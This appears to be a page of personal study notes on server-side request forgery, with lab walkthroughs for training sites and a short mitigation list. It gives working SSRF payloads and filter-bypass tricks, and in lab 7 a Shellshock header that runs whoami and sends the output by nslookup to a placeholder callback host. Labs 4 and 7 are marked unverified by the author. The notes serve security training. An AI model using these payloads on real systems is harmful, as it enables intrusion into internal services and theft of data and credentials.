[Home](../README.md) / [Web security](README.md) / Files and server

# Server-side request forgery (SSRF)

| Reference | Details |
|---|---|
| **Summary** | The server is made to send requests to destinations chosen by the attacker. |
| **Impact** | Access to internal services, administrative interfaces and cloud credentials. |
| **Typical severity** | High to Critical |
| **CWE** | [CWE-918](https://cwe.mitre.org/data/definitions/918.html) |
| **OWASP Top 10 (2025)** | A01 Broken Access Control |
| **Where to test** | URL parameters, webhooks, image import, PDF generation, `Referer` header |
| **Tools** | Burp Suite, Collaborator |
| **Remediation** | Allow only known destinations and block access to internal addresses. |
| **Practice** | 7 step-by-step labs |

**On this page:** [Description](#description) · [Impact](#impact) · [Example: an SMS feature](#example-an-sms-feature) · [Supporting tool](#supporting-tool) · [Labs](#labs) · [Labs: blind SSRF](#labs-blind-ssrf) · [TryHackMe lab](#tryhackme-lab) · [Mitigation](#mitigation)

## Description

The attacker controls an address that the server connects to. The server may then reach internal systems that are not open to the internet, or send sensitive data to an outside system. It works because internal systems often trust each other.

## Impact

- Access to internal administration pages and services.
- Disclosure of cloud credentials from the metadata service.
- Disclosure of secret keys to an external server.
- Mapping of internal networks.
- Command execution in some cases.

## Example: an SMS feature

1. The browser sends `GET /sms?server=srv3.sms.thm&msg=hello`.
2. The web server builds a new address from that input: `https://srv3.sms.thm/api/send?msg=hello`.
3. The web server calls the SMS provider and adds its secret `X-API-Key`.

If an attacker changes `server` to their own address, the web server sends them the secret key.

## Supporting tool

[webhook.site](https://webhook.site) shows incoming requests. Do not send client data to it.

## Labs

Select a lab to open its steps.

In labs 1 to 5, open a product, click **Check stock** and send the request to Repeater. The goal is to delete `carlos`.

<details>
<summary><b>Lab 1: Basic SSRF against the server itself</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The server trusts requests that originate from itself.

**Steps**

1. Change `stockApi` to `http://localhost/admin`. The admin page appears.
2. Read the delete link in the HTML.
3. Send:

```text
stockApi=http://localhost/admin/delete?username=carlos
```

</details>

<details>
<summary><b>Lab 2: SSRF against another internal system</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The administration panel is on the internal network, and Intruder identifies its address.

**Steps**

1. Send the request to Intruder with `stockApi=http://192.168.0.1:8080/admin`.
2. Mark the last number of the address and test 1 to 254.
3. One address returns 200.
4. Send `/admin/delete?username=carlos` to that address.

</details>

<details>
<summary><b>Lab 3: Blacklist filter</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The filter blocks `localhost`, `127.0.0.1` and `admin`, but alternative representations are accepted.

**Steps**

1. Use the short form `http://127.1/`. It works.
2. Encode the `a` of `admin` twice:

```text
http://127.1/%2561dmin
```

3. Send:

```text
stockApi=http://127.1/%2561dmin/delete?username=carlos
```

**Other techniques**

- `127.0.0.1` can also be written `2130706433` or `017700000001`.
- Use your own domain name that points to `127.0.0.1`.
- Use different letter case.
- Use your own URL that redirects to the target. Try different redirect codes, or a change from `http:` to `https:`.

</details>

<details>
<summary><b>Lab 4: Whitelist filter</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** Only `stock.weliketoshop.net` is allowed. The validator and the HTTP client interpret `@` and a double-encoded `#` differently.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. `http://username@stock.weliketoshop.net/` is accepted, so a name before `@` is allowed.
2. Adding `#` after the name is refused. Encode it twice as `%2523`. The odd error suggests that the server tried to connect to "username".
3. Replace the name with `localhost:80` and send:

```text
stockApi=http://localhost:80%2523@stock.weliketoshop.net/admin/delete?username=carlos
```

</details>

<details>
<summary><b>Lab 5: Through an open redirect</b></summary>

**Goal:** Delete `carlos` through the internal admin panel.

**Method:** The filter allows only the application's own domain, which contains an open redirect.

**Steps**

1. Click **Next product**. The `path` value is used for a redirect.
2. Send:

```text
stockApi=/product/nextProduct?path=http://192.168.0.12:8080/admin/delete?username=carlos
```

</details>

## Labs: blind SSRF

The server sends the request but doesn't show you the reply.

<details>
<summary><b>Lab 6: Out-of-band detection</b></summary>

**Goal:** Make the server contact you.

**Method:** Analytics software requests the URL in the `Referer` header.

**Steps**

1. Send a product page request to Repeater.
2. Put your Collaborator address in the `Referer` header and send it.
3. Poll **Collaborator**. DNS and HTTP requests confirm it.

</details>

<details>
<summary><b>Lab 7: Shellshock</b></summary>

**Goal:** Learn the name of the user on an internal server.

**Method:** Analytics software passes the `User-Agent` header to an internal server that is vulnerable to Shellshock, a Bash flaw that executes code after a function definition.

*This lab was not in my original notes. The steps come from general knowledge and have not been run again, so check each one as you go.*

**Steps**

1. Send a product page request to Intruder.
2. Set the `User-Agent` to:

```text
() { :; }; /usr/bin/nslookup $(whoami).YOUR-COLLABORATOR
```

3. Set the `Referer` to `http://192.168.0.1:8080`, mark the last number and test 1 to 255.
4. Poll **Collaborator**. The user name is the first part of the domain name. Submit it.

</details>

## TryHackMe lab

1. Create `server.py`, which saves incoming data to `data.html`.
2. Run it:

```bash
sudo chmod +x server.py && sudo python3 server.py
```

3. Make the target send a request to it.
4. Read `data.html` for information about the server.

Example addresses from the lab:

```text
http://hrms.thm/?url=localhost/url
http://hrms.thm/url.php?id=192.168.2.10/bigImage.jpg
```

## Mitigation

1. Validate the input and allow only known destinations.
2. Block unnecessary outgoing connections with a firewall.
3. Monitor for unusual requests.
4. Test regularly.

---

Previous: [Directory listing](31-directory-listing.md) | Next: [Insecure deserialization](33-insecure-deserialization.md)
